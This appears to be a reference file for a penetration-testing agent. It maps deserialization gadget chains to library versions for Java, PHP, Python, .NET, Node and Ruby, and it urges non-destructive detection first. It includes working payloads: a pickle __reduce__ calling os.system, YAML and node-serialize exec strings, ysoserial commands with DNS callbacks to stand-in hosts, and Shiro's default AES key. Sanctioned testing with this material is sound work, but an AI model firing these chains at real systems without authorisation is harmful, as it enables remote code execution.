---
name: deserialization_gadgets
description: "Deserialization gadget-chain reference — which chains apply to which libraries and versions (Java, .NET, PHP, Python, Ruby), and how to prove execution safely with sleep and DNS gadgets"
---

# Deserialization Gadgets — Chain Reference

> Deserialization is where "found it" and "exploited it" separate hardest. A
> payload that deserializes harmlessly proves nothing. This file maps which
> gadget produces which primitive, so a chain is chosen deliberately instead of
> pasted.

## The model

A deserialization attack needs three things:

```
untrusted input → deserializer accepts it → a GADGET CHAIN runs
```

The third is the hard part. Two payloads of the same class:

| Payload | Proves | Value |
|---|---|---|
| benign object of the expected class | the deserializer is reachable | low — usually by-design |
| gadget chain that calls `Runtime.exec` | full RCE | critical |

So the skill is not "find deserialization"; it is "find a chain that ends in a
primitive you can demonstrate".

---

## Spot the format

| Bytes / base64 start | Format |
|---|---|
| `ac ed 00 05` / `rO0AB` | Java serialization |
| `AAEAAAD/////` | .NET BinaryFormatter; `/wEy` LosFormatter/ViewState |
| `O:8:"` `a:2:{` | PHP `serialize` |
| `\x80\x04` / `gASV` | Python pickle |
| `\x04\x08` / `BAh` | Ruby Marshal |

## Java — ysoserial

`ysoserial <gadget> "<command>"` (wrapper on `PATH`, Java included in the sandbox) returns serialized bytes. Choose by what is
present on the classpath, not by preference.

| Gadget | Requires | Primitive | Notes |
|---|---|---|---|
| `CommonsCollections1` | commons-collections 3.1–3.2.1 | exec | only before JDK 8u72 |
| `CommonsCollections5/6/7` | commons-collections 3.1–3.2.1 | exec | work on newer JDKs; try 6 first |
| `CommonsCollections3` | commons-collections 3.1 | exec | avoids `InvokerTransformer` (old JDK) |
| `CommonsCollections2/4` | commons-collections4 4.0 | exec | |
| `CommonsBeanutils1` | commons-beanutils 1.9.2 + commons-collections 3.1 + commons-logging | exec | without collections you need a variant with another comparator |
| `Spring1` | spring-core + spring-beans 4.1.x | exec | old JDK and Spring only |
| `JRMPClient` | any, plus a listener you control | callback | proves deser without needing a chain |
| `URLDNS` | **nothing** | DNS hit | the detection payload — no execution, always safe |
| `Groovy1` | groovy | exec | |
| `Hibernate1/2` | hibernate | exec | |
| `Vaadin1` | vaadin | exec | |

**Start with `URLDNS`.** It needs no classpath knowledge, executes nothing, and
produces an out-of-band DNS hit. A DNS callback proves the deserialization sink
is live; only then spend effort on an exec chain.

```bash
ysoserial URLDNS "http://<collab-token>.oast.example" > p.bin
# send p.bin to the sink through the proxy, watch for the DNS hit
```

### Shiro

Shiro's rememberMe cookie is the single most common real-world Java deser sink.
Detection is signature-based: send `rememberMe=1`; a deleteMe cookie in the
response means Shiro is present.

```bash
ysoserial URLDNS "http://shiro.<id>.oast.fun" > p.bin   # then AES-encrypt, see below
```

The cookie is `base64(IV + AES(key, payload))`, not the raw payload. The bug is
a known key: try the default `kPH+bIxk5D2deZiIxcaaaA==` (`badsecrets <cookie>`
and public key lists) with CBC, PKCS7 and a random 16-byte IV prepended. A DNS
hit for `URLDNS` under a given key proves both the key and the sink; only then
consider an exec chain (usually a CommonsBeanutils variant that does not need
commons-collections).

Shiro 1.4.2+ uses AES-GCM, not CBC; many public scripts assume CBC, so try both.

---

## PHP — PHPGGC

`phpggc -l` lists chains; `phpggc <chain> <function> <arg>` builds the payload (on PATH, source in `/opt/phpggc`).

| Framework | Representative chains | Primitive |
|---|---|---|
| Laravel | `Laravel/RCE1..22` | exec |
| Symfony | `Symfony/RCE1..16`, `Symfony/FW1..2` | exec, file write |
| Monolog | `Monolog/RCE1..9` | exec, file write |
| Doctrine | `Doctrine/FW1`, `Doctrine/RCE1` | file write |
| Guzzle | `Guzzle/FW1`, `Guzzle/INFO1` | file write |

Choose a chain whose **minimum framework version** matches the discovered
version. `phpggc -i <chain>` prints requirements.

PHP object injection source: `unserialize()` on user input, often behind a
cookie (`laravel_session` after decrypt), a `?data=` parameter, or a queue
message.

### PHP-specific subtleties

- **PHP version**: chains are version-bound; private/protected properties
  contain NUL bytes, so send base64 or URL-encoded (`phpggc -b` / `-u`).
- **`__destruct` vs `__wakeup`**: destructor chains fire at end of request, so
  the effect happens even if the deserialization itself looks inert.
- **Disabled functions**: `disable_functions` blocks `system`/`exec` but not
  file writes; a file-write chain plus an uploaded `.php` reaches RCE anyway.

---

## Python — pickle / PyYAML

| Sink | Payload | Primitive |
|---|---|---|
| `pickle.loads(user_data)` | `__reduce__` returning `(os.system, (cmd,))` | exec |
| `yaml.load` (not `safe_load`) | `!!python/object/apply:os.system ["cmd"]` | exec |
| `jsonpickle.decode` | object with `py/reduce` | exec |

Detection first: `!!python/object/apply:socket.gethostbyname ["x.<id>.oast.fun"]`
(or the same call returned from `__reduce__`). `yaml.load` is only dangerous with
`Loader`/`UnsafeLoader`; `safe_load` rejects the tag.

```python
import pickle, os
class E:
    def __reduce__(self): return (os.system, ("id",))
pickle.dumps(E())
```

---

## .NET — ysoserial.net

`ysoserial.exe -g <gadget> -f <formatter> -c "<cmd>"` — Windows/.NET only, not in the sandbox. For ViewState start with `badsecrets` (known machineKeys); without a key, describe the sink.

| Formatter | Where it appears |
|---|---|
| `BinaryFormatter` | `ViewState` without MAC, legacy remoting |
| `LosFormatter` | `ViewState` |
| `ObjectStateFormatter` | `ViewState` |
| `Json.Net` | `TypeNameHandling.All` in config |

`TypeNameHandling.All` is the .NET equivalent of pickle: a JSON body with
`$type` fields and the app instantiates whatever is named.

---

## Node — prototype-based

Node rarely has a classic deser sink, but has equivalents:

| Sink | Payload |
|---|---|
| `eval` of `serialize-javascript` output | code in the string runs |
| `node-serialize` `unserialize` | `{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('id')}()"}` |
| `funcster` | function-string revival |

`node-serialize` is the classic: any `_$$ND_FUNC$$_` in an unserialized string
runs. Test by sending a payload that writes a file instead of a shell first.

---

## Ruby

`Marshal.load` and `YAML.load`/`unsafe_load` on user data are the sinks (Rails
cookies with the `:marshal` serializer, caches). Public universal gadget chains
depend on the Ruby and RubyGems version; confirm the sink with a DNS-only chain
for that exact version before anything else.

---

## Choosing a chain — decision procedure

1. **Classify the sink**: which language/framework? (response headers, error
   shapes, cookie names)
2. **Detect non-destructively**: `URLDNS` (Java), a chain that triggers a DNS
   lookup (PHP/Python/Ruby), a `getcwd` probe (Python). Prove the path is live.
3. **Match version**: chain requirements against the discovered version.
4. **Pick the least invasive primitive that still proves the claim**:
   callback < temp-file write (random name in `/tmp`, deleted) < exec of `id`.
5. **Execute through the proxy** so the exchange is evidence.
6. **Escalate only if needed**: a file write proves RCE class; an exec proves
   RCE. Report the smallest that is unambiguous.

---

## Evidence per primitive

| Primitive | Evidence |
|---|---|
| callback | DNS/HTTP hit with your token, timestamped |
| file write | the file fetched back from the server, content shown |
| exec | stdout containing a fresh canary |

Never report "deserialization confirmed" because a payload deserialized. Report
the primitive it produced.

---

## Anti-patterns

- Pasting a ysoserial payload with the wrong gadget for the classpath and calling
  the 500 a finding
- Using an exec chain when a `URLDNS` probe would have shown the sink was dead
- Ignoring `disable_functions` and reporting RCE when only file write worked
- Reusing a public exploit's hardcoded collaborator domain
